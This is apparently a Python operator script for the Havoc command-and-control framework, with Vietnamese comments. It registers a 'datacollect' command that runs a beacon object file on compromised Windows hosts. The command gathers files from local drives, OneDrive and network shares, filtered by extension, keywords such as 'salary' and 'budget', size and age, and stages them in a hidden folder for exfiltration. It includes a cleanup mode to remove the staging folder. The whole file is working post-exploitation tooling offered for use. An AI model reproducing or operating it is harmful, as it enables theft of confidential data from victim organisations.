
import os, sys
from havoc import Demon, RegisterCommand
from struct import pack

# ── BOF path ──────────────────────────────────────────────────────────────────
# Tìm .o file: cùng thư mục .py trước, sau đó thư mục con ObjectFiles/
_BOF_NAME = "datacollect.x64.o"

def _find_bof() -> str:
    # Thử lấy thư mục của script (không hoạt động trong Havoc exec context)
    try:
        base = os.path.dirname(os.path.abspath(__file__))
    except NameError:
        # Havoc 0.7: exec() không set __file__ → dùng CWD
        base = os.getcwd()

    # Thử cùng thư mục, rồi ObjectFiles/
    for candidate in [
        os.path.join(base, _BOF_NAME),
        os.path.join(base, "ObjectFiles", _BOF_NAME),
    ]:
        if os.path.isfile(candidate):
            return candidate

    return os.path.join(base, _BOF_NAME)  # fallback — lỗi rõ ràng khi check

_BOF_PATH = _find_bof()

# ── Argument packing (BeaconDataParse format) ─────────────────────────────────
# String z: [4B length incl. null LE] + [bytes] + [0x00]
# Integer i: [4B signed LE]
# Header:   [4B total content size LE]  ← Havoc 0.7 yêu cầu, CS tự thêm

def _pack_args(*items) -> bytes:
    """Pack mixed (str, int) list theo BeaconDataParse format + Havoc header."""
    buf = b""
    for item in items:
        if isinstance(item, str):
            enc = item.encode("utf-8") + b"\x00"
            buf += pack("<I", len(enc)) + enc
        elif isinstance(item, int):
            buf += pack("<i", item)
    return pack("<I", len(buf)) + buf   # Havoc header

# ── Validation ────────────────────────────────────────────────────────────────

def _valid_target(t: str) -> bool:
    t = t.upper()
    if t in ("LOCAL", "ONEDRIVE", "ALL", "CLEANUP"):
        return True
    return t.startswith("\\\\") or t.startswith("//") or (len(t) >= 2 and t[1] == ":")

def _valid_staging(s: str) -> bool:
    if not s:
        return False
    # Reject bare drive root: C:\ C:/ C:
    return not (len(s) <= 3 and s[1:] in (":\\", ":/", ":"))

# ── Arg parser (named flags) ──────────────────────────────────────────────────

def _parse_flags(params: tuple) -> dict | None:
    known = {"-target", "-stg", "-ext", "-kw", "-mb", "-depth", "-days", "-unc", "-cleanup"}
    args = {}
    it = iter(params)
    for token in it:
        if not token.startswith("-"):
            return None                     # positional không hỗ trợ
        if token not in known:
            return None                     # unknown flag
        try:
            args[token] = next(it)
        except StopIteration:
            return None                     # flag thiếu value
    return args

USAGE = """\
Usage:
  datacollect -stg <path> [options]
  datacollect -cleanup <path>

Options:
  -target  LOCAL|ONEDRIVE|ALL|\\\\srv\\share|C:\\path  (default: LOCAL)
  -ext     .pdf,.docx,.xlsx                          (default: tất cả)
  -kw      salary,budget                             (default: không lọc)
  -unc     \\\\server\\share  khi -target ALL
  -mb      10               giới hạn MB/file, 0=không giới hạn
  -depth   6                độ sâu file/folder 1-16
  -days    30               last-modified trong N ngày, 0=tất cả

Examples:
  datacollect -stg C:\\Temp\\.stg -ext .pdf,.docx -days 30
  datacollect -stg C:\\Temp\\.stg -target ONEDRIVE -kw salary,budget
  datacollect -stg C:\\Temp\\.stg -target ALL -unc \\\\srv\\share -mb 20
  datacollect -cleanup C:\\Temp\\.stg"""
\

def datacollect(demonID: str, *param):
    demon = Demon(demonID)

    if demon.ProcessArch == "x86":
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "[!] datacollect: chỉ hỗ trợ x64")
        return False

    # ── Parse flags ──
    flags = _parse_flags(param)
    if flags is None or (("-stg" not in flags) and ("-cleanup" not in flags)):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, f"[!] Thiếu tham số\n\n{USAGE}")
        return False

    # CLEANUP shortcut
    if "-cleanup" in flags:
        stg = flags["-cleanup"]
        if not _valid_staging(stg):
            demon.ConsoleWrite(demon.CONSOLE_ERROR, f"[!] Staging path không hợp lệ: '{stg}'")
            return False
        bof_args = _pack_args("CLEANUP", "", "", "", stg, 0, 1, 0)
        TaskID = demon.ConsoleWrite(demon.CONSOLE_TASK, f"[*] CLEANUP: {stg}")
        demon.InlineExecute(TaskID, "go", _BOF_PATH, bof_args, True)
        return TaskID

    # ── Lấy giá trị, áp default ──
    target  = flags.get("-target", "LOCAL")
    staging = flags["-stg"]
    ext     = flags.get("-ext", "")
    kw      = flags.get("-kw", "").replace(",", "|")   # BOF dùng | để OR
    unc     = flags.get("-unc", "")

    try: mb    = max(0, int(flags.get("-mb",    "10")))
    except ValueError: mb = 10

    try: depth = max(1, min(16, int(flags.get("-depth", "6"))))
    except ValueError: depth = 6

    try: days  = max(0, int(flags.get("-days",  "0")))
    except ValueError: days = 0

    max_bytes = mb * 1024 * 1024

    if not _valid_target(target):
        demon.ConsoleWrite(demon.CONSOLE_ERROR,
            f"[!] Invalid target: '{target}'\n"
            "    Use: LOCAL | ONEDRIVE | ALL | \\\\server\\share | C:\\path")
        return False

    if not _valid_staging(staging):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, f"[!] Staging path invalid: '{staging}'")
        return False

    if not os.path.isfile(_BOF_PATH):
        demon.ConsoleWrite(demon.CONSOLE_ERROR,
            f"[!] BOF file không tìm thấy: {_BOF_PATH}\n"
            f"    Đặt {_BOF_NAME} cùng thư mục hoặc trong ObjectFiles/")
        return False

    bof_args = _pack_args(target, unc, ext, kw, staging, max_bytes, depth, days)

    TaskID = demon.ConsoleWrite(demon.CONSOLE_TASK,
        f"[*] datacollect\n"
        f"    Target  : {target}" + (f" + {unc}" if unc else "") + "\n"
        f"    Ext     : {ext or '(any)'}   Keyword: {kw or '(none)'}\n"
        f"    Staging : {staging}\n"
        f"    Limit   : {mb}MB  Depth:{depth}  Days:{days or 'all'}")

    demon.InlineExecute(TaskID, "go", _BOF_PATH, bof_args, True)
    return TaskID

RegisterCommand(
    datacollect, "", "datacollect",
    "BOF: collect files from local/share/OneDrive ",
    0,
    "-stg <path> [-target <mode>] [-ext <exts>] [-kw <words>] [-mb <n>] [-depth <n>] [-days <n>]",
    USAGE
)
